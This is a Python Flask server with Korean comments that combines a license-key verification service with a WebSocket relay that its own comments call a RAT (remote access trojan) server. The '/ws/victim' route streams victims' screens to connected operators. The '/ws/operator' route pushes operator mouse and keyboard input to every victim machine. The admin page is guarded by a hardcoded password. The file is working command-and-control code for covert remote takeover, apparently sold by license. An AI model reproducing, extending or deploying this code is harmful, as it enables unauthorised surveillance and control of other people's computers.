from flask import Flask, request, jsonify, render_template_string, send_from_directory
from flask_sock import Sock
import sqlite3
import os
import secrets
import threading

app = Flask(__name__)
sock = Sock(app)
DB_FILE = "licenses.db"
ADMIN_PASS = "adadmin!"

# 글로벌 상태
victims = {}      # {victim_id: ws}
operators = set() # {ws}

def init_db():
    conn = sqlite3.connect(DB_FILE)
    conn.execute('''
        CREATE TABLE IF NOT EXISTS licenses (
            key TEXT PRIMARY KEY,
            hwid TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

@app.route('/verify', methods=['POST'])
def verify():
    data = request.json
    if not data or 'key' not in data or 'hwid' not in data:
        return jsonify({"valid": False, "msg": "Bad Request"}), 400
        
    key = data['key'].strip()
    hwid = data['hwid'].strip()
    
    conn = sqlite3.connect(DB_FILE)
    cur = conn.cursor()
    cur.execute("SELECT hwid FROM licenses WHERE key = ?", (key,))
    row = cur.fetchone()
    
    if not row:
        conn.close()
        return jsonify({"valid": False, "msg": "Invalid Key"}), 401
        
    saved_hwid = row[0]
    
    if saved_hwid is None or saved_hwid == "":
        cur.execute("UPDATE licenses SET hwid = ? WHERE key = ?", (hwid, key))
        conn.commit()
        conn.close()
        return jsonify({"valid": True, "msg": "Registered"}), 200
        
    elif saved_hwid == hwid:
        conn.close()
        return jsonify({"valid": True, "msg": "OK"}), 200
        
    else:
        conn.close()
        return jsonify({"valid": False, "msg": "HWID Mismatch"}), 403

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        pw = request.form.get('pw')
        if pw == ADMIN_PASS:
            new_key = f"SUPR-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}"
            conn = sqlite3.connect(DB_FILE)
            try:
                conn.execute("INSERT INTO licenses (key) VALUES (?)", (new_key,))
                conn.commit()
                return f"<h1>생성됨: {new_key}</h1><a href='/admin'>뒤로</a>"
            except sqlite3.IntegrityError:
                return "<h1>키 중복!</h1><a href='/admin'>뒤로</a>"
            finally:
                conn.close()
        else:
            return "<h1>비번 틀림</h1><a href='/admin'>뒤로</a>"
            
    return '''
    <form method="POST">
        관리자 비번: <input type="password" name="pw">
        <button type="submit">키 생성</button>
    </form>
    '''

# ==========================================
# 웹소켓 RAT 릴레이 라우트
# ==========================================
@sock.route('/ws/victim')
def ws_victim(ws):
    victim_id = id(ws)
    print(f"[+] Victim connected: {victim_id}")
    victims[victim_id] = ws
    
    try:
        while True:
            data = ws.receive()
            if data:
                # 피해자로부터 온 데이터(화면)를 모든 운영자에게 전송
                for op in list(operators):
                    try:
                        op.send(data)
                    except:
                        pass
    except Exception as e:
        print(f"[-] Victim disconnected: {victim_id} ({e})")
    finally:
        if victim_id in victims:
            del victims[victim_id]

@sock.route('/ws/operator')
def ws_operator(ws):
    print("[+] Operator connected")
    operators.add(ws)
    
    try:
        while True:
            data = ws.receive()
            if data:
                # 운영자로부터 온 데이터(마우스/키보드)를 모든 피해자에게 전송
                for v in list(victims.values()):
                    try:
                        v.send(data)
                    except:
                        pass
    except Exception as e:
        print(f"[-] Operator disconnected: {e}")
    finally:
        if ws in operators:
            operators.remove(ws)

if __name__ == '__main__':
    init_db()
    print("인증 및 RAT 서버 가동 중...")
    app.run(host='0.0.0.0', port=5000)
